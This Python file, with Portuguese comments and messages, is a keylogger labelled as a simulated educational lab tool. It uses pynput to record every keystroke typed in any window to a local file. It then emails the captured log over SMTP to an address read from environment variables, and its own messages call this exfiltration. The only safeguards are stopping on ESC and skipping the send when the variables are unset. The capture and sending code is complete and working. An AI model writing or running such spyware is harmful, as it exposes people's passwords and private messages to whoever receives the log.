import os
import smtplib
from datetime import datetime
from email.message import EmailMessage
from pathlib import Path
from pynput import keyboard

BASE_DIR = Path(__file__).resolve().parent
LOG_FILE = BASE_DIR / "captura_teclas.txt"


def registrar_cabecalho() -> None:
    inicio = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(f"\n--- Sessão iniciada em {inicio} ---\n")


def formatar_tecla(key) -> str:
    try:
        if key.char is not None:
            return key.char
    except AttributeError:
        pass

    mapeamento = {
        keyboard.Key.space: " ",
        keyboard.Key.enter: "\n",
        keyboard.Key.tab: "[TAB]",
        keyboard.Key.backspace: "[BACKSPACE]",
        keyboard.Key.shift: "",
        keyboard.Key.shift_r: "",
        keyboard.Key.ctrl_l: "[CTRL]",
        keyboard.Key.ctrl_r: "[CTRL]",
        keyboard.Key.alt_l: "[ALT]",
        keyboard.Key.alt_gr: "[ALT_GR]",
    }
    return mapeamento.get(key, f"[{key.name.upper()}]")


def ao_pressionar(key):
    if key == keyboard.Key.esc:
        fim = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(f"\n--- Sessão encerrada em {fim} (ESC) ---\n")
        print("\n[OK] Captura encerrada pela tecla ESC.")
        return False

    texto = formatar_tecla(key)
    if texto:
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(texto)


def enviar_log_email_simulado() -> None:
    """
    Demonstra o envio via SMTP lendo credenciais apenas de variáveis de ambiente.
    Se não houver configuração ativa, exibe uma simulação segura no terminal.
    """
    smtp_host = os.getenv("LAB_SMTP_HOST")
    smtp_port = int(os.getenv("LAB_SMTP_PORT", "587"))
    smtp_user = os.getenv("LAB_SMTP_USER")
    smtp_pass = os.getenv("LAB_SMTP_PASS")
    destinatario = os.getenv("LAB_EMAIL_DESTINO")

    if not LOG_FILE.exists():
        print("[AVISO] Arquivo de log não encontrado para envio.")
        return

    conteudo_log = LOG_FILE.read_text(encoding="utf-8")

    if not all([smtp_host, smtp_user, smtp_pass, destinatario]):
        print("[SIMULAÇÃO SMTP] Variáveis de ambiente não definidas — envio real ignorado.")
        print(f"[SIMULAÇÃO SMTP] Arquivo pronto para exfiltração simulada: {LOG_FILE}")
        print(f"[SIMULAÇÃO SMTP] Tamanho do payload: {len(conteudo_log)} caractere(s)")
        return

    msg = EmailMessage()
    msg["Subject"] = "Relatório de Laboratório - Keylogger Simulado"
    msg["From"] = smtp_user
    msg["To"] = destinatario
    msg.set_content(conteudo_log)

    with smtplib.SMTP(smtp_host, smtp_port, timeout=10) as server:
        server.starttls()
        server.login(smtp_user, smtp_pass)
        server.send_message(msg)

    print(f"[OK] Log enviado via SMTP para {destinatario}.")


if __name__ == "__main__":
    print("=== KEYLOGGER SIMULADO (FIN EDUCACIONAL) ===")
    print(f"Gravando teclas em: {LOG_FILE}")
    print("Digite um texto de teste em qualquer janela e pressione ESC para parar.\n")

    registrar_cabecalho()

    with keyboard.Listener(on_press=ao_pressionar) as listener:
        listener.join()

    enviar_log_email_simulado()